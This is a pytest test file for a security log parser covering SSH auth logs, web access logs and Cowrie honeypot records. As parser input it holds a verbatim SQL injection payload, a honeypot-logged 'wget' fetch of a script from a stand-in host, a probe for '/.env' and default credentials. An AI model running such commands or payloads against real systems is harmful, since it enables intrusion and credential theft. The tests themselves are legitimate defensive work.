from datetime import datetime, timezone

import pytest

from app.parsers import parse_line, parse_ssh_line, parse_web_line


def test_ssh_failed_password_iso_timestamp():
    ev = parse_ssh_line("2026-12-01T10:15:32+00:00 auth-01 sshd[1234]: "
                        "Failed password for root from 185.220.101.47 port 51234 ssh2")
    assert ev.event_type == "auth_failure"
    assert ev.username == "root"
    assert ev.src_ip == "185.220.101.47"
    assert ev.event_time == datetime(2026, 12, 1, 10, 15, 32, tzinfo=timezone.utc)


def test_ssh_invalid_user_checked_before_generic_failure():
    ev = parse_ssh_line("2026-12-01T10:15:32Z auth-01 sshd[1]: "
                        "Failed password for invalid user oracle from 45.95.168.12 port 40000 ssh2")
    assert ev.event_type == "invalid_user"
    assert ev.username == "oracle"


def test_ssh_accepted_publickey_classic_syslog_timestamp():
    ev = parse_ssh_line("Dec  7 09:01:02 auth-01 sshd[99]: Accepted publickey for deploy from 10.0.0.20 port 22 ssh2",
                        default_year=2026)
    assert ev.event_type == "auth_success"
    assert ev.event_time == datetime(2026, 12, 7, 9, 1, 2, tzinfo=timezone.utc)


def test_ssh_ipv6_is_supported():
    ev = parse_ssh_line("2026-12-01T10:00:00Z h sshd[1]: Failed password for bob from 2001:db8::1 port 1 ssh2")
    assert ev.src_ip == "2001:db8::1"


@pytest.mark.parametrize("line", [
    "",
    "2026-12-01T10:00:00Z h sshd[1]: Invalid user admin from 1.2.3.4 port 1",   # ignored on purpose (dup)
    "2026-12-01T10:00:00Z h sshd[1]: Connection closed by 1.2.3.4 port 1",
    "2026-12-01T10:00:00Z h cron[1]: Failed password for root from 1.2.3.4 port 1 ssh2",  # not sshd
    "2026-12-01T10:00:00Z h sshd[1]: Failed password for root from 999.1.1.1 port 1 ssh2",  # bad IP
])
def test_ssh_lines_that_should_be_skipped(line):
    assert parse_ssh_line(line) is None


def test_web_combined_format():
    ev = parse_web_line('103.20.44.81 - - [01/Dec/2026:13:00:01 +0000] "GET /.env HTTP/1.1" 404 153 "-" "gobuster/3.6"')
    assert ev.event_type == "http_request"
    assert (ev.http_method, ev.http_path, ev.http_status, ev.bytes_sent) == ("GET", "/.env", 404, 153)
    assert ev.user_agent == "gobuster/3.6"


def test_web_common_format_without_referer_and_dash_bytes():
    ev = parse_web_line('1.2.3.4 - alice [01/Dec/2026:13:00:01 -0500] "POST /login HTTP/1.1" 302 -')
    assert ev.username == "alice"
    assert ev.bytes_sent is None
    assert ev.event_time.utcoffset().total_seconds() == -5 * 3600


def test_web_keeps_sql_injection_payload_verbatim():
    payload = "/products?id=1+UNION+SELECT+username,password+FROM+users--"
    ev = parse_web_line(f'177.10.200.9 - - [01/Dec/2026:10:00:00 +0000] "GET {payload} HTTP/1.1" 500 0 "-" "sqlmap"')
    assert ev.http_path == payload


def test_nul_bytes_and_huge_fields_are_sanitized():
    ev = parse_web_line('1.2.3.4 - - [01/Dec/2026:10:00:00 +0000] "GET /a HTTP/1.1" 200 1 "-" "' + "x\x00" * 5000 + '"')
    assert "\x00" not in ev.user_agent and len(ev.user_agent) <= 2048


# --- real-world quirks found in the Loghub dataset ---------------------------------
def test_rsyslog_repeated_message_counts_every_attempt():
    ev = parse_ssh_line("Dec 10 07:13:56 LabSZ sshd[24227]: message repeated 5 times: "
                        "[ Failed password for root from 5.36.59.76 port 42393 ssh2]", default_year=2017)
    assert ev.event_type == "auth_failure" and ev.username == "root" and ev.src_ip == "5.36.59.76"
    assert ev.repeat == 5


def test_repeat_count_is_capped():
    ev = parse_ssh_line("Dec 10 07:13:56 h sshd[1]: message repeated 99999999 times: "
                        "[ Failed password for root from 5.36.59.76 port 1 ssh2]", default_year=2017)
    assert ev.repeat == 10_000


def test_normal_line_has_repeat_one():
    ev = parse_ssh_line("Dec 10 07:13:56 h sshd[1]: Failed password for root from 5.36.59.76 port 1 ssh2",
                        default_year=2017)
    assert ev.repeat == 1


def test_line_parser_rolls_year_over_from_december_to_january():
    from app.parsers import LineParser
    parse = LineParser("ssh", start_year=2017)
    dec = parse("Dec 31 23:59:58 h sshd[1]: Failed password for root from 1.2.3.4 port 1 ssh2")
    jan = parse("Jan  1 00:00:02 h sshd[1]: Failed password for root from 1.2.3.4 port 1 ssh2")
    assert (dec.event_time.year, jan.event_time.year) == (2017, 2018)
    assert jan.event_time > dec.event_time


def test_line_parser_does_not_roll_over_on_normal_month_change():
    from app.parsers import LineParser
    parse = LineParser("ssh", start_year=2017)
    parse("Mar 31 23:59:58 h sshd[1]: Failed password for root from 1.2.3.4 port 1 ssh2")
    apr = parse("Apr  1 00:00:02 h sshd[1]: Failed password for root from 1.2.3.4 port 1 ssh2")
    assert apr.event_time.year == 2017


def test_unknown_source_type_raises():
    with pytest.raises(ValueError):
        parse_line("windows", "anything")


# --- Cowrie honeypot (JSON lines) ---------------------------------------------------
def _cowrie(**rec):
    import json
    base = {"timestamp": "2026-12-08T03:12:45.123456Z", "src_ip": "45.95.168.12", "session": "a1b2"}
    return json.dumps({**base, **rec})


def test_cowrie_failed_login_keeps_username_and_password():
    from app.parsers import parse_cowrie_line
    ev = parse_cowrie_line(_cowrie(eventid="cowrie.login.failed", username="root", password="123456"))
    assert (ev.event_type, ev.username, ev.password) == ("auth_failure", "root", "123456")
    assert ev.event_time == datetime(2026, 12, 8, 3, 12, 45, 123456, tzinfo=timezone.utc)


def test_cowrie_success_is_a_honeypot_login_not_a_real_one():
    from app.parsers import parse_cowrie_line
    ev = parse_cowrie_line(_cowrie(eventid="cowrie.login.success", username="root", password="admin"))
    assert ev.event_type == "honeypot_login"     # must never feed the real-compromise rule


def test_cowrie_commands_and_downloads():
    from app.parsers import parse_cowrie_line
    cmd = parse_cowrie_line(_cowrie(eventid="cowrie.command.input", input="cd /tmp; wget http://x.test/a.sh"))
    dl = parse_cowrie_line(_cowrie(eventid="cowrie.session.file_download", url="http://x.test/a.sh", shasum="ab"))
    assert (cmd.event_type, cmd.command) == ("shell_command", "cd /tmp; wget http://x.test/a.sh")
    assert (dl.event_type, dl.command) == ("file_download", "http://x.test/a.sh")


def test_cowrie_file_download_without_url_is_a_file_write():
    # Cowrie logs "printf ... > filter" under cowrie.session.file_download too -
    # nothing came from the network, so it must not look like a download
    from app.parsers import parse_cowrie_line
    ev = parse_cowrie_line(_cowrie(eventid="cowrie.session.file_download", destfile="/root/filter",
                                   outfile="var/lib/cowrie/downloads/af77", shasum="af77",
                                   message="Saved redir contents with SHA-256 af77"))
    assert (ev.event_type, ev.command) == ("file_write", "/root/filter")


def test_cowrie_scp_upload():
    from app.parsers import parse_cowrie_line
    ev = parse_cowrie_line(_cowrie(eventid="cowrie.session.file_upload", filename="kinsing",
                                   outfile="var/lib/cowrie/downloads/9f3c", shasum="9f3c"))
    assert (ev.event_type, ev.command) == ("file_upload", "kinsing")


def test_cowrie_connections_and_client_banner():
    from app.parsers import parse_cowrie_line
    assert parse_cowrie_line(_cowrie(eventid="cowrie.session.connect")).session == "a1b2"
    conn = parse_cowrie_line(_cowrie(eventid="cowrie.session.connect", src_port=51234, dst_port=2222))
    ver = parse_cowrie_line(_cowrie(eventid="cowrie.client.version", version="SSH-2.0-Go"))
    assert (conn.event_type, conn.src_ip, conn.username) == ("connection", "45.95.168.12", None)
    assert (ver.event_type, ver.user_agent) == ("ssh_client", "SSH-2.0-Go")


@pytest.mark.parametrize("line", [
    "not json",
    "[1, 2, 3]",
    _cowrie(eventid="cowrie.session.closed"),                    # not an event we store
    _cowrie(eventid="cowrie.client.kex"),                        # nor this
    _cowrie(eventid="cowrie.login.failed", src_ip="999.1.1.1"),  # bad IP
    _cowrie(eventid="cowrie.session.connect", src_ip="172.17.0.1"),  # operator testing from the VM
    _cowrie(eventid="cowrie.session.connect", src_ip="127.0.0.1"),
    _cowrie(eventid="cowrie.login.failed", timestamp="yesterday"),
])
def test_cowrie_lines_that_are_skipped(line):
    from app.parsers import parse_cowrie_line
    assert parse_cowrie_line(line) is None


def test_line_parser_handles_honeypot():
    from app.parsers import LineParser
    ev = LineParser("honeypot")(_cowrie(eventid="cowrie.login.failed", username="pi", password="raspberry"))
    assert ev.username == "pi"


def test_sample_metadata_lines():
    from scripts.load_samples import parse
    sha = "b7" * 32
    rows = parse(f"{sha}\t108016\tELF 32-bit LSB executable, ARM\n"
                 ".gitignore\t2\tASCII text\n"           # not a sample
                 f"{sha}\tbig\tELF\n"                     # bad size
                 f"{'c' * 64}\t9\t\n")                    # no type reported
    assert rows == [(sha, 108016, "ELF 32-bit LSB executable, ARM"), ("c" * 64, 9, "unknown")]
